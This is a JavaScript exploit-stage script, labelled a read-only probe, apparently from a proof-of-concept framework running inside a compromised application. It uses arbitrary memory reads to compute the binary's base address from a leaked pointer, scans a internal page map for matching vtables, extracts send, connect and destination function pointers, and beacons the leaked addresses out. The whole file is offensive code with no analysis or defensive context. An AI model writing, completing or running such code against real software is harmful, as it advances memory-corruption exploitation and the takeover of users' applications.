// probe509 — read-only connection/sender state (no message sent).
let base = 0n, WP = 0n, conn = 0n, pageID = 0n, pagePtr = 0n, senderVt = 0n, sendF = 0n, connF = 0n, dstF = 0n;
function u32at(addr) { try { return read_uint32(read_memory(Number(addr), 4, 'P509'), 0) >>> 0; } catch (e) { return -1; } }
function u64at(addr) { try { return BigInt.asUintN(64, read64(Number(addr))); } catch (e) { return 0n; } }
function poc_prepare() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    WP = u64at(base + 0x336e268n);
    conn = u64at(WP + 0x20n);
    const map = u64at(WP + 0x78n);
    let mask = 0;
    try { mask = Number(BigInt.asUintN(32, read64(Number(map - 8n)))) & 0xffff; } catch (e) {}
    const pvt = base + 0x31bc320n, svt = base + 0x31bc398n;
    for (let i = 0; i <= mask && i < 0x400 && pageID === 0n; i++) {
      try {
        const key = u64at(map + BigInt(i * 16));
        if (key === 0n || key === 0xffffffffffffffffn) continue;
        const val = u64at(map + BigInt(i * 16 + 8));
        if (val < 0x1000n) continue;
        if (u64at(val) === pvt && u64at(val + 0x20n) === svt) { pageID = key; pagePtr = val; }
      } catch (e) {}
    }
    senderVt = u64at(pagePtr + 0x20n);
    if (senderVt > 0x1000n) {
      sendF = u64at(senderVt + 0x10n);
      connF = u64at(senderVt + 0x20n);
      dstF = u64at(senderVt + 0x28n);
    }
    const c58 = u32at(conn + 0x58n), c5c = u32at(conn + 0x5cn), c60 = u32at(conn + 0x60n);
    beacon('P509', `pageID=0x${pageID.toString(16)}|page=0x${pagePtr.toString(16)}|conn=0x${conn.toString(16)}|c58=0x${(c58>>>0).toString(16)}|c5c=0x${(c5c>>>0).toString(16)}|c60=0x${(c60>>>0).toString(16)}|senderVt=0x${senderVt.toString(16)}|sendF=0x${sendF.toString(16)}|connF=0x${connF.toString(16)}|dstF=0x${dstF.toString(16)}`);
  } catch (e) { beacon('P509ERR', String(e)); }
  globalThis.POC_ROUNDS = 1;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() { return false; }
function poc_finish() {}
